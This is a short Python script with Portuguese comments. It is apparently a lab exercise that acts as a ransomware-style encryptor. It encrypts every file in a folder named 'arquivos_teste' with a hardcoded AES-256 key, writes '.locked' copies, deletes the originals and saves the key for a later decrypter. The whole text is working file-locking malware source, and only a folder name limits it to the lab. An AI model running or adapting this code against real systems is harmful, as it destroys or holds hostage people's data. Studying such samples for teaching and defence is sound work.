import os
import pyaes

# Chave de 32 bytes (AES-256) - so para laboratorio
chave = b"0123456789abcdef0123456789abcdef"

# Salva a chave para o decrypter usar depois
with open("chave.key", "wb") as f:
    f.write(chave)

pasta = "arquivos_teste"
for nome in os.listdir(pasta):
    caminho = os.path.join(pasta, nome)
    with open(caminho, "rb") as f:
        dados = f.read()
    aes = pyaes.AESModeOfOperationCTR(chave)
    dados_criptografados = aes.encrypt(dados)
    with open(caminho + ".locked", "wb") as f:
        f.write(dados_criptografados)
    os.remove(caminho)
    print(f"Criptografado: {nome} -> {nome}.locked")

print("Concluido. Chave salva em chave.key")
